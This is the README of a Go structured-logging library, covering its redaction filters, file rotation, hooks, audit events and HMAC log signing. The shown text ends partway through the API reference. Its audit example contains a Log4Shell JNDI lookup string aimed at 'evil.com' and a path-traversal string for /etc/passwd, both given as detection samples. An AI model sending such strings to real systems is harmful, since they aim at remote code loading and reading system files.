# DD - Structured Logging for Go

[![Go Version](https://img.shields.io/badge/Go-1.25+-00ADD8?style=flat&logo=go)](https://go.dev/)
[![Documentation](https://img.shields.io/badge/docs-cybergo.dev-blue.svg)](https://www.cybergo.dev/dd)
[![pkg.go.dev](https://pkg.go.dev/badge/github.com/cybergodev/dd.svg)](https://pkg.go.dev/github.com/cybergodev/dd)
[![License](https://img.shields.io/badge/license-MIT-brightgreen.svg)](LICENSE)
[![Security](https://img.shields.io/badge/security-policy-blue.svg)](SECURITY.md)

A thread-safe structured logging library for Go with zero external dependencies: text/JSON output, built-in sensitive-data filtering, file rotation, and HMAC-signed audit logging.

**[中文文档](README_zh-CN.md)** | **[www.cybergo.dev/dd](https://www.cybergo.dev/dd)**

---

## Features

| Feature | Description |
|---------|-------------|
| **Thread-Safe** | All methods safe for concurrent use; lock-free reads on hot paths |
| **Zero-Allocation Hot Path** | Buffer pooling keeps simple, structured, and JSON logging at 0 allocs/op |
| **Structured Logging** | Type-safe field constructors, text/JSON formats, customizable JSON field names |
| **Sensitive-Data Filtering** | 69 built-in patterns (credentials, cards, tokens, JNDI/Log4Shell), custom regex support |
| **Log Rate Limiting** | Per-second message/byte budgets with drop or sample strategies |
| **File Output** | Size-based rotation, gzip compression, age/count retention |
| **Audit & Integrity** | Security-event audit trail, per-line HMAC signing and verification |
| **Lifecycle Hooks** | Before/after log, filter, rotate, close, and error hooks |
| **Zero Dependencies** | Go standard library only |

---

## Installation

```bash
go get github.com/cybergodev/dd
```

**Requirements:** Go 1.25+

API reference: [pkg.go.dev/github.com/cybergodev/dd](https://pkg.go.dev/github.com/cybergodev/dd)

---

## Quick Start

### Package-Level Functions

```go
package main

import "github.com/cybergodev/dd"

func main() {
    // Zero setup - use package-level functions (default level: Info)
    dd.Debug("Debug message")  // Hidden by default (level is Info)
    dd.Info("Application started")
    dd.Warn("Cache miss")
    dd.Error("Connection failed")
    // dd.Fatal("Critical error")  // Terminates the process via os.Exit(1)

    // Structured logging with fields
    dd.InfoWith("Request processed",
        dd.String("method", "GET"),
        dd.Int("status", 200),
        dd.Float64("duration_ms", 45.67),
    )
}
```

### File Logging

```go
package main

import (
    "log"

    "github.com/cybergodev/dd"
)

func main() {
    cfg := dd.DefaultConfig()
    cfg.Targets = []dd.OutputTarget{dd.FileOutput("logs/app.log")}

    logger, err := dd.New(cfg)
    if err != nil {
        log.Fatalf("failed to create logger: %v", err)
    }
    defer logger.Close()

    logger.Info("Application started")
    logger.InfoWith("User login",
        dd.String("user_id", "12345"),
        dd.String("ip", "192.168.1.100"),
    )
}
```

---

## Configuration

### Preset Configurations

```go
// Default - Info level, text format, caller info
logger, err := dd.New(dd.DefaultConfig())

// Development - Debug level, caller info
logger, err := dd.New(dd.DevelopmentConfig())

// JSON - JSON format, Debug level
logger, err := dd.New(dd.JSONConfig())

// Production - Info level, JSON format, RFC3339 timestamps, caller info
logger, err := dd.New(dd.ProductionConfig())
```

> All presets enable basic sensitive-data filtering by default (see
> [Security Features](#security-features)).
>
> The zero `Config{}` is valid but **not** equivalent to `DefaultConfig()`
> (it logs at Debug level with time/level/caller decorations disabled) —
> always start from `DefaultConfig()` or a preset.

### Custom Configuration

```go
cfg := dd.DefaultConfig()
cfg.Level = dd.LevelDebug
cfg.Format = dd.FormatJSON
cfg.DynamicCaller = true  // Show caller file:line

// File output with rotation
fileTarget := dd.FileOutput("logs/app.log") // Defaults: 100MB / 10 backups / 30 days / no compress
fileTarget.MaxSizeMB = 100                  // Rotate at 100MB
fileTarget.MaxBackups = 10                  // Keep 10 backups
fileTarget.MaxAge = 30 * 24 * time.Hour     // Delete after 30 days
fileTarget.Compress = true                  // Gzip old files
cfg.Targets = []dd.OutputTarget{fileTarget}

logger, err := dd.New(cfg)
if err != nil {
    log.Fatalf("failed to create logger: %v", err)
}
defer logger.Close()
```

Use `cfg.Clone()` to derive independent copies from a base config:

```go
base := dd.DefaultConfig()
base.Format = dd.FormatJSON

appCfg := base.Clone() // JSON/Sampling/Security/Hooks/Audit are deep-copied
appCfg.Targets = []dd.OutputTarget{dd.FileOutput("app.log")}
```

### Output Targets

The `Targets` field controls where log output goes. Use the helper constructors
(an empty `Targets` writes to stdout):

```go
cfg := dd.DefaultConfig()
cfg.Targets = []dd.OutputTarget{
    dd.ConsoleOutput(),                  // stdout
    dd.FileOutput("logs/app.log"),       // file with rotation
    dd.CustomOutput(customWriter),       // any io.Writer
}
logger, err := dd.New(cfg)
```

### Configure Package-Level Functions

The package-level functions (`dd.Debug()`, `dd.Info()`, etc.) use a default
logger. Use `InitDefault()` to customize its behavior (safe to call again to
reconfigure; the previous default logger is closed after a short drain delay):

```go
package main

import "github.com/cybergodev/dd"

func main() {
    // Configure the default logger for package-level functions
    cfg := dd.DefaultConfig()
    cfg.Level = dd.LevelDebug
    cfg.DynamicCaller = false  // Disable caller file:line output

    if err := dd.InitDefault(cfg); err != nil {
        panic(err)
    }

    // Now these use your configuration
    dd.Debug("Debug message")      // No caller info
    dd.Info("Application started") // No caller info

    // Re-enable caller info
    cfg.DynamicCaller = true
    if err := dd.InitDefault(cfg); err != nil {
        panic(err)
    }

    dd.Info("With caller info")    // Shows file:line
}
```

Alternatively, build a logger and promote it with `dd.SetDefault(logger)`.

### JSON Customization

```go
cfg := dd.JSONConfig()
cfg.JSON.FieldNames = &dd.JSONFieldNames{
    Timestamp: "@timestamp",  // ELK standard
    Level:     "severity",
    Message:   "msg",
    Caller:    "source",
    Fields:    "attributes",   // Custom name for structured fields
}
cfg.JSON.PrettyPrint = true  // For development

logger, err := dd.New(cfg)
if err != nil {
    log.Fatalf("failed to create logger: %v", err)
}
```

> **Note:** `cfg.JSON` is `nil` in `DefaultConfig()` and `DevelopmentConfig()`
> (the JSON and Production presets initialize it). To customize JSON output
> from those presets, initialize first: `cfg.JSON = dd.DefaultJSONOptions()`.

### JSON Lines (JSONL) Guarantees

`FormatJSON` output is JSON Lines: every entry is exactly **one compact JSON
object + `\n`**, written to each writer in a single `Write` call. Messages with
newlines, control characters, or invalid UTF-8 are escaped, so a line is always
parseable on its own. `BufferedWriter` flushes newline-terminated entries at
line boundaries, so an entry is never split across a rotation boundary. Two
caveats:

- `cfg.JSON.PrettyPrint = true` spans multiple lines per entry — **not valid
  JSONL**; keep it off for file targets consumed by aggregators/parsers.
- Preset timestamps are second-precision (`RFC3339`). Set
  `cfg.TimeFormat = time.RFC3339Nano` for sub-second ordering.

The library is write-side only: reading JSONL files back (and per-line
verification via `IntegritySigner.Verify`) is the caller's job — a
`bufio.Scanner` (raise its buffer for lines over 64KB) or `json.Decoder` works.

---

## Security Features

### Sensitive Data Filtering

Sensitive-data filtering is **enabled by default** in every preset (`DefaultConfig()`,
`DevelopmentConfig()`, `JSONConfig()`, `ProductionConfig()`) using the basic
pattern set:

```go
logger, err := dd.New(dd.DefaultConfig()) // Basic filtering already active
if err != nil {
    log.Fatalf("failed to create logger: %v", err)
}

// Automatic filtering (basic patterns)
logger.Info("password=secret123")           // -> password=[REDACTED]
logger.Info("api_key=sk-abc123")            // -> api_key=[REDACTED]
logger.Info("credit_card=4532015112830366") // -> credit_card=[REDACTED]
// Email addresses require the full filter:
//   cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelStandard)
```

To change coverage, replace `cfg.Security` with one of the presets:

| Preset | Filter | Coverage |
|--------|--------|----------|
| `DefaultSecurityConfig()` | Basic | 38 patterns: passwords, API keys and tokens (incl. AWS access keys), credit cards, SSN, phone numbers, database/message-queue connection strings, PEM private keys, JNDI injection |
| `SecurityConfigForLevel(SecurityLevelStandard)` | Full | All 69 built-in patterns: adds emails, IP addresses (v4/v6), JWTs, obfuscated JNDI variants, international identifiers, and more |
| `HealthcareConfig()` | Full + PHI | Standard plus extended healthcare patterns (diagnosis codes, MRN/patient IDs, HICN) |
| `FinancialConfig()` | Full + PCI | Standard plus extended financial patterns (SWIFT/BIC, IBAN, CVV, bank account, ABA routing numbers) |
| `GovernmentConfig()` | Full + Gov | Standard plus extended identity patterns (passports, driver's licenses, US Tax ID/EIN, UK NINO, Canadian SIN, case numbers) |

Or use `SecurityConfigForLevel()` for programmatic selection
(each level only selects the sensitive-data filter; rate limiting, audit
logging, and integrity signing are configured separately):

```go
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelDevelopment) // No filtering
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelBasic)       // Basic
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelStandard)    // Standard (full filter)
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelStrict)      // Strict: full + confidential/internal-ID patterns
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelParanoid)    // Maximum: strict + IDs, amounts, UUIDs
```

### Custom Patterns

```go
// Start from scratch...
filter := dd.NewEmptySensitiveDataFilter()
filter.AddPatterns(
    `(?i)internal_token[:\s=]+[^\s]+`,
    `(?i)session_id[:\s=]+[^\s]+`,
)

// ...or extend a built-in filter:
// filter := dd.NewSensitiveDataFilter()                 // full filter (all 69 patterns)
// filter := dd.DefaultSecurityConfig().SensitiveFilter  // basic filter (38 patterns)
// filter.AddPatterns(`(?i)internal_token[:\s=]+[^\s]+`)

// NewCustomSensitiveDataFilter validates patterns up front and returns an error
filter, err := dd.NewCustomSensitiveDataFilter(
    `(?i)internal_token[:\s=]+[^\s]+`,
    `(?i)session_id[:\s=]+[^\s]+`,
)
if err != nil { /* invalid pattern */ }

cfg := dd.DefaultConfig()
cfg.Security = &dd.SecurityConfig{
    SensitiveFilter: filter,
}
logger, err := dd.New(cfg)
if err != nil {
    log.Fatalf("failed to create logger: %v", err)
}
```

Filters also support runtime management:

```go
filter.AddPattern(`(?i)ssn[:\s=]+[^\s]+`) // Add one pattern (validated)
filter.PatternCount()                      // Number of registered patterns
filter.ClearPatterns()                     // Remove all patterns
filter.Disable() / filter.Enable()         // Toggle without losing patterns
filter.IsEnabled()
filter.GetFilterStats()                    // dd.FilterStats: TotalFiltered, TotalRedactions, TotalTimeouts, PatternCount, ...
```

### Disable Filtering (Max Performance)

```go
cfg := dd.DefaultConfig()
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelDevelopment)
// Nil filter = no pattern scanning. Message size / writer caps still apply.
```

### Log Rate Limiting

Prevent log flooding under failure cascades (misbehaving components logging in
a loop). Rate limiting is off by default; enable it via `SecurityConfig`:

```go
cfg := dd.DefaultConfig()
cfg.Security.RateLimitConfig = dd.DefaultRateLimitConfig()
cfg.Security.RateLimitConfig.MaxMessagesPerSecond = 1000 // Default: 10,000
cfg.Security.RateLimitConfig.MaxBytesPerSecond = 5 << 20 // Default: 10MB
cfg.Security.RateLimitConfig.Strategy = dd.RateLimitStrategySample // or Drop (default)

logger, err := dd.New(cfg)
```

| Strategy | Behavior when over limit |
|----------|--------------------------|
| `RateLimitStrategyDrop` | Drop excess messages (default) |
| `RateLimitStrategySample` | Keep 1 in `SamplingRate` messages |
| `RateLimitStrategyThrottle` | Currently behaves like Drop (the logger never blocks) |

> Fatal-level messages always bypass rate limiting so a fatal log is never
> silently dropped. With `Config.Audit` configured, over-limit events emit a
> `RATE_LIMIT_EXCEEDED` audit event.

---

## Structured Logging

### Field Types

```go
logger.InfoWith("All field types",
    dd.String("user", "alice"),
    dd.Int("count", 42),
    dd.Int64("id", 9876543210),
    dd.Float64("score", 98.5),
    dd.Bool("active", true),
    dd.Time("created_at", time.Now()),
    dd.Duration("elapsed", 150*time.Millisecond),
    dd.Err(errors.New("connection failed")),
    dd.ErrWithStack(errors.New("critical error")), // Include stack trace
    dd.Any("tags", []string{"vip", "premium"}),
)
```

### Field Chaining

```go
// Create logger entry with persistent fields
userLogger := logger.WithFields(
    dd.String("service", "user-api"),
    dd.String("version", "1.0.0"),
)

// All logs include service and version
userLogger.Info("User authenticated")
userLogger.InfoWith("Profile loaded", dd.String("user_id", "123"))

// Chain more fields
requestLogger := userLogger.WithFields(
    dd.String("request_id", "req-abc-123"),
)
requestLogger.Info("Processing request")
```

---

## Output Management

### Multiple Outputs

```go
// Console + file using Targets
cfg := dd.DefaultConfig()
cfg.Targets = []dd.OutputTarget{
    dd.ConsoleOutput(),
    dd.FileOutput("logs/app.log"),
}
logger, err := dd.New(cfg)

// Or use MultiWriter for advanced scenarios
fileWriter, err := dd.NewFileWriter("logs/app.log", dd.DefaultFileWriterConfig())
if err != nil { /* handle error */ }
defer func() { _ = fileWriter.Close() }() // best-effort cleanup

multiWriter := dd.NewMultiWriter(os.Stdout, fileWriter)

cfg = dd.DefaultConfig()
cfg.Targets = []dd.OutputTarget{dd.CustomOutput(multiWriter)}
logger, err = dd.New(cfg)
```

### Buffered Writes (High Throughput)

```go
fileWriter, err := dd.NewFileWriter("logs/app.log", dd.DefaultFileWriterConfig())
if err != nil { /* handle error */ }

bufferedWriter, err := dd.NewBufferedWriter(fileWriter, dd.DefaultBufferedWriterConfig())
if err != nil { /* handle error */ }
defer func() { _ = bufferedWriter.Close() }() // IMPORTANT: flushes remaining data and closes the underlying writer

cfg := dd.DefaultConfig()
cfg.Targets = []dd.OutputTarget{dd.CustomOutput(bufferedWriter)}
logger, err := dd.New(cfg)
```

### Dynamic Writer Management

```go
logger, err := dd.New()
if err != nil { /* handle error */ }

fileWriter, err := dd.NewFileWriter("logs/dynamic.log", dd.DefaultFileWriterConfig())
if err != nil { /* handle error */ }
defer func() { _ = fileWriter.Close() }() // best-effort cleanup; the writer outlives AddWriter/RemoveWriter

if err := logger.AddWriter(fileWriter); err != nil { /* handle error */ }
if err := logger.RemoveWriter(fileWriter); err != nil { /* handle error */ }

fmt.Printf("Writers: %d\n", logger.WriterCount())
```

---

## Context & Tracing

### Context Keys

```go
ctx := context.Background()
ctx = dd.WithTraceID(ctx, "trace-abc123")
ctx = dd.WithSpanID(ctx, "span-def456")
ctx = dd.WithRequestID(ctx, "req-789xyz")

// Pattern 1: Extract context values and pass to WithFields
entry := logger.WithFields(
    dd.String("trace_id", dd.GetTraceID(ctx)),
    dd.String("span_id", dd.GetSpanID(ctx)),
)
entry.InfoWith("Processing request", dd.String("user", "alice"))

// Pattern 2: Use helper function for extraction
func extractTraceFields(ctx context.Context) []dd.Field {
    var fields []dd.Field
    if traceID := dd.GetTraceID(ctx); traceID != "" {
        fields = append(fields, dd.String("trace_id", traceID))
    }
    if spanID := dd.GetSpanID(ctx); spanID != "" {
        fields = append(fields, dd.String("span_id", spanID))
    }
    return fields
}

traceFields := extractTraceFields(ctx)
logger.InfoWith("User action", append(traceFields,
    dd.String("action", "login"),
)...)
```

> **Note:** Always use a valid parent context (e.g., `context.Background()`), never `nil`.
> Log methods do not accept a context, so context values are **not** picked up
> automatically — pass them as fields at the call site as shown above.

### Custom Context Extractors

`ContextExtractors` run for every log entry. They receive `context.Background()`
(there is no request context to hand them), so use them for process-global
enrichment only — hostname, service name, environment:

```go
tenantExtractor := func(ctx context.Context) []dd.Field {
    hostname, _ := os.Hostname()
    return []dd.Field{dd.String("hostname", hostname)}
}

cfg := dd.DefaultConfig()
cfg.ContextExtractors = []dd.ContextExtractor{tenantExtractor}
logger, err := dd.New(cfg)
```

---

## Hooks

Hooks run at well-defined lifecycle points. Register them via `HooksConfig`:

| Hook Event | Triggered when |
|------------|----------------|
| `HookBeforeLog` | Before a log entry is written (return an error to **abort** the entry; Fatal is exempt — it is always written so the process terminates) |
| `HookAfterLog` | After a log entry is successfully written |
| `HookOnFilter` | When sensitive data is redacted (carries the field key, never the value) |
| `HookOnRotate` | When a log file is rotated |
| `HookOnClose` | When the logger is closed |
| `HookOnError` | When a write error occurs |

```go
hooks := dd.NewHooksFromConfig(dd.HooksConfig{
    BeforeLog: []dd.Hook{
        func(ctx context.Context, hctx *dd.HookContext) error {
            fmt.Printf("Before: %s\n", hctx.Message)
            return nil
        },
    },
    AfterLog: []dd.Hook{
        func(ctx context.Context, hctx *dd.HookContext) error {
            fmt.Printf("After: %s\n", hctx.Message)
            return nil
        },
    },
    OnError: []dd.Hook{
        func(ctx context.Context, hctx *dd.HookContext) error {
            fmt.Printf("Error: %v\n", hctx.Error)
            return nil
        },
    },
})

cfg := dd.DefaultConfig()
cfg.Hooks = hooks
logger, err := dd.New(cfg)

// Register more hooks at runtime
if err := logger.AddHook(dd.HookOnRotate, func(ctx context.Context, hctx *dd.HookContext) error {
    fmt.Println("Log rotated")
    return nil
}); err != nil { /* handle error */ }
```

> By default, hook execution stops at the first hook error. Set
> `HooksConfig.ErrorHandler` to run all hooks and route errors to your own handler.

---

## Audit Logging

### Audit Events

Attach an audit config to your logger and sensitive-data redactions plus
rate-limit events are recorded automatically as signed-or-plain audit events:

```go
cfg := dd.DefaultConfig()

auditCfg := dd.DefaultAuditConfig() // JSON to os.Stderr, async buffer of 1000
cfg.Audit = &auditCfg               // Wire audit events into the logger

logger, err := dd.New(cfg)
if err != nil { /* handle error */ }
defer logger.Close()
```

Or create a standalone audit logger to record your own security detections —
redaction, rate limiting, ReDoS, security violations, path traversal, and
integrity violations are provided as event vocabulary:

```go
auditLogger, err := dd.NewAuditLogger(dd.DefaultAuditConfig())
if err != nil { /* handle error */ }
defer auditLogger.Close()

// Log security events
auditLogger.LogSensitiveDataRedaction("password=*", "password", "Password redacted")
auditLogger.LogPathTraversalAttempt("../../../etc/passwd", "Path traversal blocked")
auditLogger.LogSecurityViolation("LOG4SHELL", "Pattern detected", map[string]any{
    "input": "${jndi:ldap://evil.com/a}",
})

// Also available: LogRateLimitExceeded, LogReDoSAttempt, LogIntegrityViolation
stats := auditLogger.Stats() // Event counts by type
```

Use `dd.VerifyAuditEvent(entry, signer)` to verify a previously written audit line.

### Log Integrity

```go
// Create signer with auto-generated secret key
integrityCfg, err := dd.DefaultIntegrityConfigSafe()
if err != nil { /* handle error */ }

signer, err := dd.NewIntegritySigner(integrityCfg)
if err != nil { /* handle error */ }

// Sign log messages
message := "Critical audit event"
signature := signer.Sign(message) // Format: [SIG:timestamp:sequence:hmac]
fmt.Printf("Signed: %s %s\n", message, signature)

// Sign a message together with its structured fields
sigWithFields := signer.SignFields("User login", []dd.Field{dd.String("user_id", "42")})

// Verify signature
result, err := signer.Verify(message + " " + signature)
if err == nil && result.Valid {
    fmt.Println("Signature valid")
}
```

> Wire the signer into audit output with `AuditConfig.IntegritySigner = signer`.
> Each audit line is signed independently (no chaining): verification detects
> edits to a line's content, not deletion or reordering — verify every line in
> file order and check that sequence numbers are consecutive to catch those.
> The signer maintains a monotonically increasing sequence number — see
> `GetSequence()`, `ResetSequence()`, and `Stats()` for monitoring.

---

## Testing

### LoggerRecorder

Use `LoggerRecorder` to capture and assert log output in tests:

```go
recorder := dd.NewLoggerRecorder()

// Create a logger that writes to the recorder
logger, err := recorder.NewLogger()
if err != nil { /* handle error */ }

logger.InfoWith("User login",
    dd.String("user_id", "123"),
    dd.String("action", "login"),
)

// Assert on captured entries
fmt.Printf("Total entries: %d\n", recorder.Count())           // 1
fmt.Printf("Has entries: %v\n", recorder.HasEntries())         // true

// Inspect the last entry
entry := recorder.LastEntry()
fmt.Printf("Level: %v\n", entry.Level)      // Info
fmt.Printf("Message: %s\n", entry.Message)  // "User login"

// Search entries
recorder.ContainsMessage("User login")          // true
recorder.ContainsField("user_id")               // true
recorder.GetFieldValue("user_id")               // "123"
recorder.EntriesAtLevel(dd.LevelInfo)           // []LogEntry{...}

// Also available
recorder.Entries()   // All captured entries
recorder.Clear()     // Reset between test cases
recorder.SetFormat(dd.FormatJSON) // Parse output in JSON mode
```

---

## Advanced Features

### Log Sampling

Reduce log volume in high-throughput scenarios:

```go
cfg := dd.DefaultConfig()
sampling := dd.DefaultSamplingConfig() // Initial=100, Thereafter=100, Tick=1s
sampling.Thereafter = 10               // Then log 1 in every 10 (per second)
cfg.Sampling = &sampling
logger, err := dd.New(cfg)
// Traffic below 100 messages/second is never sampled; only bursts are reduced.
// Set Tick=0 for process-lifetime counters instead of per-second budgets.
```

### Field Validation

Enforce naming conventions on field keys:

```go
// Strict snake_case validation
logger.SetFieldValidation(dd.StrictSnakeCaseConfig())

// Also available: StrictCamelCaseConfig(), DefaultFieldValidationConfig()
// Conventions: NamingConventionSnakeCase, NamingConventionCamelCase,
//              NamingConventionPascalCase, NamingConventionKebabCase

// Custom validation
fv := &dd.FieldValidationConfig{
    Mode:                     dd.FieldValidationWarn,
    Convention:               dd.NamingConventionSnakeCase,
    AllowCommonAbbreviations: true, // Accept ID, URL, HTTP, ...
    EnableSecurityValidation: true, // Log4Shell / homograph detection
}
logger.SetFieldValidation(fv)
```

> Logging methods do not return errors, so both `Warn` and `Strict` modes emit a
> diagnostic to stderr and the field is still logged — `Strict` only changes the
> diagnostic wording. Validation is disabled by default.

### Dynamic Level Resolution

Adjust log levels at runtime based on conditions:

```go
var errorCount atomic.Int64

resolver := func(ctx context.Context) dd.LogLevel {
    if errorCount.Load() > 100 {
        return dd.LevelWarn  // Reduce logging under high error rate
    }
    return dd.LevelDebug
}

// At construction time (Config.LevelResolver)
cfg := dd.DefaultConfig()
cfg.LevelResolver = resolver
logger, err := dd.New(cfg)

// Or at runtime
logger.SetLevelResolver(resolver)
```

### Custom Fatal Handler

`Fatal`/`Fatalf` write the entry, flush and close the logger, then terminate
the process via `os.Exit(1)` — deferred functions do not run. Set
`FatalHandler` to take over the termination step; it runs after the logger is
already flushed and closed, and **must terminate the process itself** (if it
returns without exiting, execution continues normally and deferred functions run):

```go
cfg := dd.DefaultConfig()
cfg.FatalHandler = func() {
    // Logger is already flushed and closed here.
    // Release your own resources, then exit:
    os.Exit(1)
}
logger, err := dd.New(cfg)
```

### Write Error Handling

By default, writer errors are silently ignored. Set a handler to route them to
metrics or a fallback sink:

```go
logger.SetWriteErrorHandler(func(w io.Writer, err error) {
    fmt.Fprintf(os.Stderr, "log write failed: %v\n", err)
})
```

### Graceful Shutdown

Use `Shutdown` for clean shutdown with timeout:

```go
logger, err := dd.New(dd.DefaultConfig())
if err != nil { /* handle error */ }
defer func() {
    ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
    defer cancel()
    if err := logger.Shutdown(ctx); err != nil {
        fmt.Fprintf(os.Stderr, "Logger shutdown error: %v\n", err)
    }
}()
```

The default logger can be shut down through the package layer too:

```go
dd.InitDefault(dd.DefaultConfig())
defer dd.Close()                 // simple
dd.Shutdown(ctx)                 // bounded teardown with timeout
```

### Debug Utilities

Quick data inspection. `Text`/`JSON` write to stdout **without** security
filtering — never use them with secrets:

```go
dd.Text(myStruct)                      // Pretty-printed output
dd.Textf("Value: %v", data)            // Formatted text
dd.JSON(myStruct)                      // JSON with caller info
dd.JSONF("Result: %v", data)           // Formatted JSON

// Print family: goes through the default logger (LevelInfo, security filtered)
dd.Print(myStruct)
dd.Printf("count=%d", n)

// Exit helpers: print then os.Exit(0) — debug only
dd.Exit(myStruct)
dd.Exitf("unreachable: %v", state)

// Text/JSON also available on logger instances
logger.Text(myStruct)
logger.JSON(myStruct)
```

---

## API Reference

### Log Levels

| Constant | Value | Description |
|----------|-------|-------------|
| `dd.LevelDebug` | 0 | Detailed diagnostic info |
| `dd.LevelInfo` | 1 | General operational messages (default) |
| `dd.LevelWarn` | 2 | Warning conditions |
| `dd.LevelError` | 3 | Error conditions |
| `dd.LevelFatal` | 4 | Severe errors (terminates the process) |

### Package-Level Functions

```go
// Simple logging
dd.Debug(args ...any)
dd.Info(args ...any)
dd.Warn(args ...any)
dd.Error(args ...any)
dd.Fatal(args ...any)  // Terminates the process

// Formatted logging
dd.Debugf(format string, args ...any)
dd.Infof(format string, args ...any)
dd.Warnf(format string, args ...any)
dd.Errorf(format string, args ...any)
dd.Fatalf(format string, args ...any)

// Structured logging
dd.InfoWith(msg string, fields ...dd.Field)
dd.ErrorWith(msg string, fields ...dd.Field)
// ... DebugWith, WarnWith, FatalWith

// Global logger management
dd.InitDefault(cfg ...Config) error  // Initialize (or reconfigure) the default logger
dd.SetDefault(logger *Logger)
dd.Default() *Logger                 // Get default logger
dd.DefaultWithErr() (*Logger, error) // Get default logger with init error
dd.DefaultInitError() error          // Check if default init failed
dd.SetLevel(level LogLevel) error
dd.GetLevel() LogLevel

// Generic level logging
dd.Log(level LogLevel, args ...any)
dd.Logf(level LogLevel, format string, args ...any)
dd.LogWith(level LogLevel, msg string, fields ...Field)

// Level check functions
dd.IsLevelEnabled(level LogLevel) bool
dd.IsDebugEnabled()  // + IsInfoEnabled, IsWarnEnabled, IsErrorEnabled, IsFatalEnabled

// Print functions (filtered, uses LevelInfo)
dd.Print(args ...any)
dd.Println(args ...any)
dd.Printf(format string, args ...any)

// Field chaining (package-level)
dd.WithFields(fields ...Field) *LoggerEntry
dd.WithField(key string, value any) *LoggerEntry

// Sampling
dd.SetSampling(config *SamplingConfig)
dd.GetSampling() *SamplingConfig

// Lifecycle
dd.Flush() error
dd.Close() error                       // Close the default logger
dd.Shutdown(ctx context.Context) error // Graceful close with timeout
dd.AddWriter(w io.Writer) error
dd.RemoveWriter(w io.Writer) error
dd.WriterCount() int

// Debug utilities (raw stdout, unfiltered — see Debug Utilities above)
dd.Text(data ...any) / dd.Textf(format string, args ...any)
dd.JSON(data ...any) / dd.JSONF(format string, args ...any)
dd.Exit(data ...any) / dd.Exitf(format string, args ...any)  // Print then os.Exit(0)
```

### Logger Methods

```go
logger, err := dd.New()

// Simple logging
logger.Info(args ...any)
logger.Infof(format string, args ...any)
logger.InfoWith(msg string, fields ...Field)

// Generic level logging
logger.Log(level LogLevel, args ...any)
logger.Logf(level LogLevel, format string, args ...any)
logger.LogWith(level LogLevel, msg string, fields ...Field)

// Print methods (filtered, uses LevelInfo)
logger.Print(args ...any)
logger.Println(args ...any)
logger.Printf(format string, args ...any)

// Level management
logger.SetLevel(level LogLevel) error
logger.GetLevel() LogLevel
logger.IsLevelEnabled(level LogLevel) bool
logger.IsDebugEnabled() bool    // + IsInfoEnabled, IsWarnEnabled, IsErrorEnabled, IsFatalEnabled
logger.SetLevelResolver(resolver LevelResolver)
logger.GetLevelResolver() LevelResolver

// Writer management
logger.AddWriter(w io.Writer) error
logger.RemoveWriter(w io.Writer) error
logger.WriterCount() int

// Lifecycle
logger.Flush() error
logger.Close() error
logger.Shutdown(ctx context.Context) error  // Graceful shutdown with timeout
logger.IsClosed() bool

// Field chaining
logger.WithFields(fields ...Field) *LoggerEntry
logger.WithField(key string, value any) *LoggerEntry

// Security
logger.SetSecurityConfig(config *SecurityConfig)
logger.GetSecurityConfig() *SecurityConfig
logger.ActiveFilterGoroutines() int32
logger.WaitForFilterGoroutines(timeout time.Duration) bool

// Error handling
logger.SetWriteErrorHandler(handler WriteErrorHandler)

// Context extractors
logger.AddContextExtractor(extractor ContextExtractor) error
logger.SetContextExtractors(extractors ...ContextExtractor) error
logger.GetContextExtractors() []ContextExtractor

// Hooks
logger.AddHook(event HookEvent, hook Hook) error
logger.SetHooks(registry *HookRegistry) error
logger.GetHooks() *HookRegistry

// Sampling
logger.SetSampling(config *SamplingConfig)
logger.GetSampling() *SamplingConfig

// Field validation
logger.SetFieldValidation(config *FieldValidationConfig)
logger.GetFieldValidation() *FieldValidationConfig
```

### Field Constructors

```go
dd.String(key, value string)
dd.Int(key string, value int)
dd.Int8(key string, value int8)
dd.Int16(key string, value int16)
dd.Int32(key string, value int32)
dd.Int64(key string, value int64)
dd.Uint(key string, value uint)
dd.Uint8(key string, value uint8)
dd.Uint16(key string, value uint16)
dd.Uint32(key string, value uint32)
dd.Uint64(key string, value uint64)
dd.Float32(key string, value float32)
dd.Float64(key string, value float64)
dd.Bool(key string, value bool)
dd.Time(key string, value time.Time)
dd.Duration(key string, value time.Duration)
dd.Err(err error)                    // Error field (key: "error")
dd.ErrWithKey(key string, err error) // Error field with custom key
dd.ErrWithStack(err error)           // Error with stack trace
dd.Any(key string, value any)        // Any type
```

### Security API

```go
// Preset configs
dd.DefaultSecurityConfig() // Basic (default in all presets)
dd.SecurityConfigForLevel(dd.SecurityLevelStandard) // Full
dd.HealthcareConfig()      // Full + PHI
dd.FinancialConfig()       // Full + financial
dd.GovernmentConfig()      // Full + identity

// Level-based selection
dd.SecurityConfigForLevel(level SecurityLevel) *SecurityConfig
// Levels: SecurityLevelDevelopment, Basic, Standard, Strict, Paranoid

// Sensitive data filters
filter := dd.NewSensitiveDataFilter()          // Full: all 69 built-in patterns
filter := dd.NewEmptySensitiveDataFilter()     // No patterns
filter, err := dd.NewCustomSensitiveDataFilter(patterns ...string)

// Filter methods
filter.AddPattern(pattern string) error
filter.AddPatterns(patterns ...string) error
filter.ClearPatterns()
filter.PatternCount() int
filter.Enable() / filter.Disable()
filter.IsEnabled() bool
filter.GetFilterStats() FilterStats
filter.WaitForGoroutines(timeout time.Duration) bool
filter.Close() bool

// Rate limiting
dd.DefaultRateLimitConfig() *RateLimitConfig
// Fields: MaxMessagesPerSecond, MaxBytesPerSecond, BurstSize,
//         Strategy, SamplingRate
// Strategies: RateLimitStrategyDrop (default), Sample, Throttle
```

### Audit & Integrity API

```go
// Audit
dd.DefaultAuditConfig() AuditConfig
dd.NewAuditLogger(cfg AuditConfig) (*AuditLogger, error)
dd.VerifyAuditEvent(entry string, signer *IntegritySigner) *AuditVerificationResult

auditLogger.Log(event AuditEvent)
auditLogger.LogSensitiveDataRedaction(pattern, field, message string)
auditLogger.LogRateLimitExceeded(message string, metadata map[string]any)
auditLogger.LogSecurityViolation(violationType, message string, metadata map[string]any)
auditLogger.LogReDoSAttempt(pattern, message string)
auditLogger.LogIntegrityViolation(message string, metadata map[string]any)
auditLogger.LogPathTraversalAttempt(path, message string)
auditLogger.Stats() AuditStats
auditLogger.Close() error

// Integrity
integrityCfg, err := dd.DefaultIntegrityConfigSafe() // Auto-generated key
